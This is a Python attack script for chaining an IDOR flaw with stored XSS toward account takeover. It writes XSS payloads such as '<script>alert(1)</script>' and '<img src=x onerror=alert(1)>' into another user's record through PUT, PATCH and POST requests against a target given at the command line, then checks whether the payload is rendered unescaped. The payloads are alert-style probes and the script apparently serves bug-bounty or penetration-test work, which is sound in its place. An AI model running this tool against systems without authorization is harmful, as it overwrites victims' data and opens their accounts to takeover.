#!/usr/bin/env python3
"""
idor_xss_chain.py

IDOR → XSS → ATO (Account Takeover) Chaining Module
Tip #4: Chain IDOR with XSS for Account Takeover

If you've found an IDOR where you can change data of others:
- Modify it to XSS payload
- If inputs are not sanitized & variables are echo'd without escaping
- Then: IDOR → XSS → ATO
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin
from datetime import datetime
import re

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# Safe XSS test payloads (for testing only)
XSS_TEST_PAYLOADS = [
    '<b>test</b>',
    '<i>test</i>',
    '<script>alert(1)</script>',  # Standard test
    '<img src=x onerror=alert(1)>',
    '"><script>alert(1)</script>',
    "javascript:alert(1)",
]

def test_idor_with_xss(base_url, endpoint, param_name, victim_id, attacker_id, session):
    """
    Test IDOR vulnerability by modifying victim's data with XSS payload.
    
    Tip #4 Methodology:
    1. Find IDOR where you can change data of others
    2. Modify victim's data to XSS payload
    3. Check if XSS executes when victim views their data
    4. If yes: IDOR → XSS → ATO chain possible
    """
    results = {
        'endpoint': endpoint,
        'param': param_name,
        'victim_id': victim_id,
        'attacker_id': attacker_id,
        'idor_confirmed': False,
        'xss_injection_success': False,
        'xss_reflection': False,
        'ato_possible': False,
        'test_results': []
    }
    
    # Step 1: Test IDOR - can attacker modify victim's data?
    for payload in XSS_TEST_PAYLOADS[:3]:  # Limit to 3 payloads
        try:
            # Attempt to modify victim's data with XSS payload
            # This would typically be a PUT/PATCH request
            test_url = f"{endpoint}?{param_name}={victim_id}"
            
            # Try different methods
            for method in ['PUT', 'PATCH', 'POST']:
                try:
                    if method == 'PUT':
                        resp = session.put(
                            test_url,
                            json={'name': payload, 'email': f'test+{payload}@example.com'},
                            timeout=10,
                            verify=False
                        )
                    elif method == 'PATCH':
                        resp = session.patch(
                            test_url,
                            json={'name': payload},
                            timeout=10,
                            verify=False
                        )
                    else:  # POST
                        resp = session.post(
                            test_url,
                            data={param_name: victim_id, 'name': payload},
                            timeout=10,
                            verify=False
                        )
                    
                    if resp.status_code in [200, 201, 204]:
                        results['idor_confirmed'] = True
                        results['xss_injection_success'] = True
                        
                        # Step 2: Check if XSS payload is reflected
                        # Simulate victim viewing their profile
                        view_url = f"{endpoint}?{param_name}={victim_id}"
                        view_resp = session.get(view_url, timeout=10, verify=False)
                        
                        if payload in view_resp.text:
                            results['xss_reflection'] = True
                            
                            # Check if payload is not escaped
                            if payload.replace('<', '&lt;') not in view_resp.text:
                                results['ato_possible'] = True
                        
                        results['test_results'].append({
                            'payload': payload,
                            'method': method,
                            'status': resp.status_code,
                            'reflected': payload in view_resp.text if 'view_resp' in locals() else False
                        })
                        
                        break  # Success, no need to try other methods
                
                except Exception as e:
                    continue
        
        except Exception as e:
            results['test_results'].append({
                'payload': payload,
                'error': str(e)
            })
    
    return results

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 idor_xss_chain.py <BASE_URL> [endpoint] [param] [victim_id] [attacker_id]")
        print("Example: python3 idor_xss_chain.py http://target.com /api/user id 123 456")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/api/user'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'id'
    victim_id = sys.argv[4] if len(sys.argv) > 4 else '1'
    attacker_id = sys.argv[5] if len(sys.argv) > 5 else '2'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"idor_xss_chain_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("IDOR → XSS → ATO Chaining Test")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print(f"Victim ID: {victim_id}")
    print(f"Attacker ID: {attacker_id}")
    print("")
    print("Tip #4: Chain IDOR with XSS for Account Takeover")
    print("  - Test if IDOR allows modifying victim's data")
    print("  - Inject XSS payload into victim's data")
    print("  - Check if XSS executes when victim views data")
    print("  - If yes: IDOR → XSS → ATO chain possible")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'IDORXSSChain/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint)
    
    # Test IDOR → XSS chain
    results = test_idor_with_xss(base_url, full_endpoint, param_name, victim_id, attacker_id, session)
    
    # Save results
    summary_path = os.path.join(results_dir, 'idor_xss_chain_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'timestamp': timestamp,
            'test_config': {
                'endpoint': endpoint,
                'param': param_name,
                'victim_id': victim_id,
                'attacker_id': attacker_id
            },
            'results': results
        }, f, indent=2)
    
    print(f"[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  IDOR confirmed: {results['idor_confirmed']}")
    print(f"  XSS injection success: {results['xss_injection_success']}")
    print(f"  XSS reflection: {results['xss_reflection']}")
    print(f"  ATO possible: {results['ato_possible']}")
    
    if results['ato_possible']:
        print("\n  [CRITICAL] IDOR → XSS → ATO chain confirmed!")
        print("    An attacker can modify victim's data with XSS payloads")
        print("    When victim views their data, XSS executes")
        print("    This enables Account Takeover attacks")

if __name__ == "__main__":
    main()




